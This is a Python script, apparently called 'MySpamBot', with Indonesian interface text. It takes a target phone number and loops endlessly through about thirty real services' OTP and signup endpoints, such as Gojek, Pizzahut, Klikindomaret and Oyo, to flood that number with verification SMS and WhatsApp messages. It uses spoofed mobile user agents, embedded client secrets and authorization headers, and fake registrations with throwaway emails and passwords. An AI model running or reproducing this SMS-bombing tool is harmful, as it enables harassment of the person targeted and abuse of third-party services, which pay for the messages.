import json
import os
import random
import re
import subprocess
import sys
import time

try:
    import bs4
    import requests
    import urllib3
except ImportError:
    for pkg in ("requests", "urllib3", "beautifulsoup4"):
        subprocess.check_call([sys.executable, "-m", "pip", "install", pkg])
    import bs4
    import requests
    import urllib3

from bs4 import BeautifulSoup as bs
from urllib3.exceptions import InsecureRequestWarning

urllib3.disable_warnings(InsecureRequestWarning)

# Terminal colors
hijau = "\033[1;92m"
putih = "\033[1;97m"
abu = "\033[1;90m"
kuning = "\033[1;93m"
ungu = "\033[1;95m"
merah = "\033[1;91m"
biru = "\033[1;96m"


def autoketik(s, delay=0.02):
    for c in s + "\n":
        sys.stdout.write(c)
        sys.stdout.flush()
        time.sleep(delay)


def countdown(time_sec):
    bulan_bulan = {
        "January": "Januari",
        "February": "Februari",
        "March": "Maret",
        "April": "April",
        "May": "Mei",
        "June": "Juni",
        "July": "Juli",
        "August": "Agustus",
        "September": "September",
        "October": "Oktober",
        "November": "November",
        "December": "Desember",
    }
    hari_hari = {
        "Sunday": "Minggu",
        "Monday": "Senin",
        "Tuesday": "Selasa",
        "Wednesday": "Rabu",
        "Thursday": "Kamis",
        "Friday": "Jum'at",
        "Saturday": "Sabtu",
    }

    while time_sec > 0:
        mins, secs = divmod(time_sec, 60)
        timeformat = (
            f"\033[1;97m[\033[1;93m•\033[1;97m] Silakan Menunggu Dalam Waktu "
            f"\033[1;92m{mins:02d}:{secs:02d}"
        )
        waktu = time.localtime()
        keterangan_jam = time.strftime("%H:%M:%S", waktu)
        keterangan_tanggal = time.strftime("%d", waktu)
        bulan = bulan_bulan.get(time.strftime("%B", waktu), "")
        keterangan_tahun = time.strftime("%Y", waktu)
        hari = hari_hari.get(time.strftime("%A", waktu), "")

        print(
            f"{timeformat} | {biru}{hari}, {keterangan_tanggal} {bulan} "
            f"{keterangan_tahun} | {kuning}Waktu {keterangan_jam}",
            end="\r",
        )
        time.sleep(1)
        time_sec -= 1
    print("")


def safe_request(name, method, url, timeout=10, **kwargs):
    try:
        resp = requests.request(method.upper(), url, timeout=timeout, **kwargs)
        print(f"{abu}[{name}] -> HTTP {resp.status_code}")
        return resp
    except requests.exceptions.RequestException as exc:
        print(f"{merah}[{name}] -> Gagal/Error: {type(exc).__name__}")
        return None


def tanya(nomor):
    while True:
        a = input(
            f"{merah}Apakah Anda ingin mengulangi Spam Tools? y/t\n"
            f"{putih}Input Anda: {hijau}"
        ).strip()
        if a in ("y", "Y"):
            start(nomor, 1)
            return
        elif a in ("t", "T"):
            autoketik(f"{hijau}Berhasil Keluar Dari Tools")
            sys.exit(0)
        else:
            print(f"{kuning}Masukkan Pilihan Dengan Benar (y/t)")


def run_primary_batch(nomor, b, c):
    safe_request(
        "Ktbs",
        "GET",
        f"https://core.ktbs.io/v2/user/registration/otp/{nomor}",
    )
    safe_request(
        "Klikwa",
        "POST",
        "https://api.klikwa.net/v1/number/sendotp",
        headers={
            "user-agent": "Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36",
            "Authorization": "Basic QjMzOkZSMzM=",
            "Content-Type": "application/json",
        },
        data=json.dumps({"number": "+880" + b}),
    )
    safe_request(
        "Payfaz",
        "POST",
        "https://api.payfazz.com/v2/phoneVerifications",
        data={"phone": "0" + nomor},
        headers={
            "Host": "api.payfazz.com",
            "accept": "*/*",
            "origin": "https://www.payfazz.com",
            "user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "referer": "http://www.payfazz.com/register/BEN6ZF74XL",
            "accept-encoding": "gzip, deflate, br",
            "accept-language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
        },
    )
    safe_request(
        "SecuredAPI",
        "POST",
        f"https://securedapi.confirmtkt.com/api/platform/register?mobileNumber={nomor}",
        headers={
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/23.0.1271.64 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.8",
            "Connection": "keep-alive",
        },
    )
    safe_request(
        "Matahari",
        "POST",
        "https://www.matahari.com/rest/V1/thorCustomers/registration-resend-otp",
        headers={
            "Host": "www.matahari.com",
            "user-agent": "Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
            "content-type": "application/json",
            "accept": "*/*",
            "x-requested-with": "XMLHttpRequest",
            "origin": "https://www.matahari.com",
            "referer": "https://www.matahari.com/customer/account/create/",
        },
        data=json.dumps(
            {"otp_request": {"mobile_number": nomor, "mobile_country_code": "+880"}}
        ),
    )
    safe_request(
        "Battlefront",
        "POST",
        "https://battlefront.danacepat.com/v1/auth/common/phone/send-code",
        headers={
            "user-agent": "Android/9;vivo/vivo 1902;KtaKilat/3.7.5;Device/;Android_ID/590bc36d99d6dddb;Channel/google_play;Ga_ID/bce68810-4f8a-4675-9452-e0d8565c9a50"
        },
        data={"mobile_no": b},
    )
    safe_request(
        "Pinjamindo",
        "GET",
        f"https://appapi.pinjamindo.co.id/api/v1/custom/send_verify_code?mobile=62{b}&af_id=1603255661130-6766273395770306663&app=pinjamindo&b=vivo&c=GooglePlay&gaid=bce68810-4f8a-4675-9452-e0d8565c9a50&instance_id=eEARw8yXQImtIANt3oU0zh&is_root=0&l=in&m=vivo+1902&os=android&r=9&sdk=28&simulator=0&t=1432349188&v=10011&sign=46565D573B5BB08099A60A3414F265550092E215",
    )
    safe_request(
        "Jumpstart",
        "POST",
        "https://api.jumpstart.id/graphql",
        headers={
            "user-agent": "Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36",
            "content-type": "application/json",
        },
        data=json.dumps(
            {
                "operationName": "CheckPhoneNoAndGenerateOtpIfNotExist",
                "variables": {"phoneNo": "+880" + b},
                "query": "query CheckPhoneNoAndGenerateOtpIfNotExist($phoneNo: String!) {\n  checkPhoneNoAndGenerateOtpIfNotExist(phoneNo: $phoneNo)\n}\n",
            }
        ),
    )
    safe_request(
        "Asani",
        "POST",
        "https://api.asani.co.id/api/v1/send-otp",
        headers={
            "user-agent": "Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36",
            "content-type": "application/json",
        },
        data=json.dumps({"phone": "62" + b, "email": "akuntesnuyul@gmail.com"}),
    )
    safe_request(
        "Depop",
        "PUT",
        "https://webapi.depop.com/api/auth/v1/verify/phone",
        data=json.dumps({"phone_number": nomor, "country_code": "ID"}),
        headers={
            "Host": "webapi.depop.com",
            "accept": "application/json, text/plain, */*",
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.101 Mobile Safari/537.36",
            "Content-Type": "application/json",
        },
    )
    safe_request(
        "Klikindomaret",
        "GET",
        f"https://account-api-v1.klikindomaret.com/api/PreRegistration/SendOTPSMS?NoHP={nomor}",
        headers={
            "Host": "account-api-v1.klikindomaret.com",
            "user-agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
            "content-type": "application/json",
            "accept": "*/*",
            "origin": "https://account.klikindomaret.com",
        },
    )
    safe_request(
        "Qtva",
        "POST",
        "https://qtva.id/page/frames.php?f=eVBDUVU0NE1DTStQTmgvallDaTA0QT09&p=RUtYZFBydUdXTmVWMUtnc3M1ZmtnVFpMSXRxTWlvQUduaTR6VFZzRk00UT0=&hc=bmFSencyM2FmUWxmckV4Y0pXdEVOQ1pYZW5pY0pXSlBENHZSaCtJNmtTSnR0SHJWeEJaOUhWZHVSUHpRcXhWTg==",
        data={
            "namaDepan": "Tahalu" + str(random.randrange(11, 99999)),
            "emailNope": nomor,
            "password": "Indo" + str(random.randrange(111, 999)),
            "konfirmasiPass": "Indo" + str(random.randrange(111, 999)),
        },
        headers={
            "Host": "qtva.id",
            "Connection": "keep-alive",
            "Accept": "text/html, */*; q=0.01",
            "X-Requested-With": "XMLHttpRequest",
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "https://qtva.id",
            "Referer": "https://qtva.id/page/register/siswa",
        },
    )
    safe_request(
        "Icq",
        "POST",
        "https://u.icq.net/api/v14/rapi/auth/sendCode",
        data=json.dumps(
            {
                "reqId": "64708-1593781791",
                "params": {
                    "phone": c,
                    "language": "en-US",
                    "route": "sms",
                    "devId": "ic1rtwz1s1Hj1O0r",
                    "application": "icq",
                },
            }
        ),
        headers={
            "accept": "*/*",
            "content-type": "application/json",
            "User-Agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36",
        },
    )
    safe_request(
        "Cairin",
        "POST",
        "https://app.cairin.id/v1/app/sms/sendCaptcha",
        data={
            "haveImageCode": "0",
            "fileName": "6f8c3b90c845f09ff1bfe714a30aede8",
            "phone": nomor,
            "imageCode": "",
            "userImei": "",
            "type": "registry",
        },
        headers={
            "user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-J320M Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/86.0.4240.110 Mobile Safari/537.36"
        },
    )
    safe_request(
        "MapclubCms",
        "POST",
        "https://cmsapi.mapclub.com/api/signup-otp",
        data={"phone": nomor},
        headers={
            "Connection": "keep-alive",
            "User-Agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36",
        },
    )
    safe_request(
        "Bukuwarung",
        "POST",
        "https://api-v2.bukuwarung.com/api/v2/auth/otp/send",
        headers={
            "Host": "api-v2.bukuwarung.com",
            "user-agent": "Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
            "content-type": "application/json",
            "accept": "application/json, text/plain, */*",
        },
        data=json.dumps(
            {
                "action": "LOGIN_OTP",
                "countryCode": "+880",
                "deviceId": "test-1",
                "method": "WA",
                "phone": nomor,
                "clientId": "2e3570c6-317e-4524-b284-980e5a4335b6",
                "clientSecret": "S81VsdrwNUN23YARAL54MFjB2JSV2TLn",
            }
        ),
    )
    safe_request(
        "MapclubBeryllium",
        "POST",
        "https://beryllium.mapclub.com/api/member/registration/sms/otp",
        headers={
            "Host": "beryllium.mapclub.com",
            "content-type": "application/json",
            "accept": "application/json, text/plain, */*",
            "user-agent": "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.101 Mobile Safari/537.36",
            "origin": "https://www.mapclub.com",
        },
        data=json.dumps({"account": nomor}),
    )
    safe_request(
        "Danacita",
        "GET",
        "https://api.danacita.co.id/users/send_otp/?mobile_phone=" + nomor,
        headers={
            "user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36"
        },
    )
    safe_request(
        "Kredito",
        "POST",
        "https://app-api.kredito.id/client/v1/common/verify-code/send",
        data=json.dumps(
            {
                "event": "default_verification",
                "mobilePhone": b,
                "sender": "jatissms",
            }
        ),
        headers={
            "Content-Type": "application/json; charset=UTF-8",
            "User-Agent": "okhttp/3.11.0 Dalvik/2.1.0 (Linux; U; Android 9; vivo 1902 Build/PPR1.180610.011)",
        },
    )
    safe_request(
        "Maucash",
        "GET",
        f"https://japi.maucash.id/welab-user/api/v1/send-sms-code?mobile={b}&channelType=0",
        headers={
            "Host": "japi.maucash.id",
            "accept": "application/json, text/plain, */*",
            "user-agent": "okhttp/3.12.1",
        },
    )
    safe_request(
        "Gojek",
        "POST",
        "https://api.gojekapi.com/v5/customers",
        data={
            "email": "nsjwwiwiwisnsnn12@gmail.com",
            "name": "akuinginterbang12",
            "phone": c,
            "signed_up_country": "ID",
        },
        headers={
            "X-Platform": "Android",
            "Host": "api.gojekapi.com",
            "User-Agent": "okhttp/3.12.1",
        },
    )
    safe_request(
        "Harvestcake",
        "POST",
        "https://harvestcakes.com/register",
        data={"phone": b},
        headers={
            "user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36"
        },
    )
    safe_request(
        "Oyo",
        "POST",
        "https://identity-gateway.oyorooms.com/identity/api/v1/otp/generate_by_phone?locale=id",
        data=json.dumps(
            {
                "phone": b,
                "country_code": "+880",
                "country_iso_code": "ID",
                "nod": "4",
                "send_otp": "true",
                "devise_role": "Consumer_Guest",
            }
        ),
        headers={
            "Host": "identity-gateway.oyorooms.com",
            "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
        },
    )
    safe_request(
        "Foa",
        "POST",
        "https://foreignadmits.com/api/register-otp-generate-student",
        data={"mobile": f"62{nomor[1:]}", "countryCode": "+880"},
    )
    safe_request(
        "Tokko",
        "POST",
        "https://api.tokko.io/graphql",
        headers={
            "Host": "api.tokko.io",
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
        },
        data=json.dumps(
            {
                "operationName": "generateOTP",
                "variables": {
                    "generateOtpInput": {
                        "phoneNumber": "+880" + nomor,
                        "hashCode": "",
                        "channel": "WHATSAPP",
                        "userType": "MERCHANT",
                    }
                },
                "query": "mutation generateOTP($generateOtpInput: GenerateOtpInput!) {\n  generateOtp(generateOtpInput: $generateOtpInput) {\n    phoneNumber\n  }\n}\n",
            }
        ),
    )
    safe_request(
        "Carsome",
        "POST",
        "https://www.carsome.id/website/login/sendSMS",
        headers={
            "Host": "www.carsome.id",
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
        },
        data=json.dumps({"username": nomor, "optType": 1}),
    )
    safe_request(
        "Alodokter",
        "POST",
        "https://www.alodokter.com/login-with-phone-number",
        headers={
            "Host": "www.alodokter.com",
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Linux; Android 11; vivo 2007) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.45 Mobile Safari/537.36",
        },
        data=json.dumps({"user": {"phone": "0" + nomor}}),
    )
    safe_request(
        "Pizzahut",
        "POST",
        "https://api-prod.pizzahut.co.id/customer/v1/customer/register",
        headers={
            "Host": "api-prod.pizzahut.co.id",
            "content-type": "application/json;charset=UTF-8",
            "user-agent": "Mozilla/5.0 (Linux; Android 11; vivo 2007) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.45 Mobile Safari/537.36",
        },
        data=json.dumps(
            {
                "email": "aldigg088@gmail.com",
                "first_name": "Xenzi",
                "last_name": "Wokwokw",
                "password": "Aldi++/67",
                "phone": "0" + nomor,
                "birthday": "2000-01-02",
            }
        ),
    )
    safe_request(
        "Misteraladin",
        "POST",
        "https://m.misteraladin.com/api/members/v2/otp/request",
        headers={
            "Host": "m.misteraladin.com",
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Linux; Android 11; CPH2325) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 Mobile Safari/537.36",
        },
        data=json.dumps(
            {
                "phone_number_country_code": "62",
                "phone_number": nomor,
                "type": "register",
            }
        ),
    )


def run_alternative_batch(nomor, b, c):
    safe_request(
        "Alt-Klikindomaret",
        "GET",
        f"https://account-api-v1.klikindomaret.com/api/PreRegistration/SendOTPSMS?NoHP={nomor}",
        headers={
            "Host": "account-api-v1.klikindomaret.com",
            "user-agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
            "content-type": "application/json",
            "accept": "*/*",
        },
    )
    safe_request(
        "Alt-Qtva",
        "POST",
        "https://qtva.id/page/frames.php?f=eVBDUVU0NE1DTStQTmgvallDaTA0QT09&p=RUtYZFBydUdXTmVWMUtnc3M1ZmtnVFpMSXRxTWlvQUduaTR6VFZzRk00UT0=&hc=bmFSencyM2FmUWxmckV4Y0pXdEVOQ1pYZW5pY0pXSlBENHZSaCtJNmtTSnR0SHJWeEJaOUhWZHVSUHpRcXhWTg==",
        data={
            "namaDepan": "Tahalu" + str(random.randrange(11, 99999)),
            "emailNope": nomor,
            "password": "Indo" + str(random.randrange(111, 999)),
            "konfirmasiPass": "Indo" + str(random.randrange(111, 999)),
        },
        headers={
            "Host": "qtva.id",
            "X-Requested-With": "XMLHttpRequest",
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        },
    )
    safe_request(
        "Alt-Kredito",
        "POST",
        "https://app-api.kredito.id/client/v1/common/verify-code/send",
        data=json.dumps(
            {
                "event": "default_verification",
                "mobilePhone": b,
                "sender": "jatissms",
            }
        ),
        headers={
            "Content-Type": "application/json; charset=UTF-8",
            "User-Agent": "okhttp/3.11.0 Dalvik/2.1.0 (Linux; U; Android 9; vivo 1902 Build/PPR1.180610.011)",
        },
    )
    safe_request(
        "Alt-Gojek",
        "POST",
        "https://api.gojekapi.com/v5/customers",
        data={
            "email": "nsjwwiwiwisnsnn12@gmail.com",
            "name": "akuinginterbang12",
            "phone": c,
            "signed_up_country": "ID",
        },
        headers={
            "X-Platform": "Android",
            "Host": "api.gojekapi.com",
            "User-Agent": "okhttp/3.12.1",
        },
    )
    safe_request(
        "Alt-Harvestcake",
        "POST",
        "https://harvestcakes.com/register",
        data={"phone": b},
        headers={
            "user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36"
        },
    )
    safe_request(
        "Alt-Oyo",
        "POST",
        "https://identity-gateway.oyorooms.com/identity/api/v1/otp/generate_by_phone?locale=id",
        data=json.dumps(
            {
                "phone": b,
                "country_code": "+880",
                "country_iso_code": "ID",
                "nod": "4",
                "send_otp": "true",
                "devise_role": "Consumer_Guest",
            }
        ),
        headers={
            "Host": "identity-gateway.oyorooms.com",
            "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
        },
    )
    safe_request(
        "Alt-Foa",
        "POST",
        "https://foreignadmits.com/api/register-otp-generate-student",
        data={"mobile": f"62{nomor[1:]}", "countryCode": "+880"},
    )
    safe_request(
        "Alt-Tokko",
        "POST",
        "https://api.tokko.io/graphql",
        headers={
            "Host": "api.tokko.io",
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
        },
        data=json.dumps(
            {
                "operationName": "generateOTP",
                "variables": {
                    "generateOtpInput": {
                        "phoneNumber": "+880" + nomor,
                        "hashCode": "",
                        "channel": "WHATSAPP",
                        "userType": "MERCHANT",
                    }
                },
                "query": "mutation generateOTP($generateOtpInput: GenerateOtpInput!) {\n  generateOtp(generateOtpInput: $generateOtpInput) {\n    phoneNumber\n  }\n}\n",
            }
        ),
    )
    safe_request(
        "Alt-Carsome",
        "POST",
        "https://www.carsome.id/website/login/sendSMS",
        headers={
            "Host": "www.carsome.id",
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
        },
        data=json.dumps({"username": nomor, "optType": 1}),
    )
    safe_request(
        "Alt-Pizzahut",
        "POST",
        "https://api-prod.pizzahut.co.id/customer/v1/customer/register",
        headers={
            "Host": "api-prod.pizzahut.co.id",
            "content-type": "application/json;charset=UTF-8",
            "user-agent": "Mozilla/5.0 (Linux; Android 11; vivo 2007) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.45 Mobile Safari/537.36",
        },
        data=json.dumps(
            {
                "email": "aldigg088@gmail.com",
                "first_name": "Xenzi",
                "last_name": "Wokwokw",
                "password": "Aldi++/67",
                "phone": "0" + nomor,
                "birthday": "2000-01-02",
            }
        ),
    )
    safe_request(
        "Alt-Misteraladin",
        "POST",
        "https://m.misteraladin.com/api/members/v2/otp/request",
        headers={
            "Host": "m.misteraladin.com",
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Linux; Android 11; CPH2325) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 Mobile Safari/537.36",
        },
        data=json.dumps(
            {
                "phone_number_country_code": "62",
                "phone_number": nomor,
                "type": "register",
            }
        ),
    )


def jam(nomor):
    autoketik("Program Berjalan!")
    b = nomor[1:12]
    c = "62" + b
    rto = 0

    try:
        for _ in range(10):
            run_primary_batch(nomor, b, c)
            autoketik(f"{hijau}Siklus Selesai")
            countdown(120)

    except requests.exceptions.ConnectionError:
        print("")
        autoketik("--Request Time Out--")
        print(f"{putih}Proses Automatis dialihkan ke Requests Alternatif{hijau}")
        run_alternative_batch(nomor, b, c)
        countdown(120)
        rto = 1

    except (urllib3.exceptions.NewConnectionError, urllib3.exceptions.ProtocolError, TimeoutError):
        print("")
        autoketik("--Connection / Timeout Error, mencoba lagi setelah jeda singkat--")
        time.sleep(10)
        rto = 1

    except KeyboardInterrupt:
        print("")
        tanya(nomor)
        return

    if rto == 1:
        time.sleep(20)
    start(nomor, 1)


def start(nomor, x):
    os.system("cls" if os.name == "nt" else "clear")
    if x == 0:
        autoketik(f"{merah}Infinite Loop Spam to {putih}{nomor} {merah}is {hijau}Ready!")
    else:
        autoketik("--reboot wait 15 second--")
        time.sleep(15)
        os.system("cls" if os.name == "nt" else "clear")
        autoketik(f"{merah}Mengulang Spam ke Nomor : {nomor}.....{hijau}")
    jam(nomor)


def main():
    os.system("cls" if os.name == "nt" else "clear")
    autoketik(f"Selamat datang di {merah}MySpamBot")
    print(
        f"{kuning}Author      : {hijau}Ricky Khairul Faza\n"
        f"{kuning}Github      : {merah}github.com/rickyfazaa\n"
        f"{kuning}Instagram   : {biru}instagram.com/rickyfazaa"
    )
    nomor = input(f"{hijau}Masukkan Nomor Target: {putih}").strip()
    print(nomor)
    start(nomor, 0)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        autoketik(f"{merah}Batal\n{hijau}--Keluar Dari Tools--")
        sys.exit(0)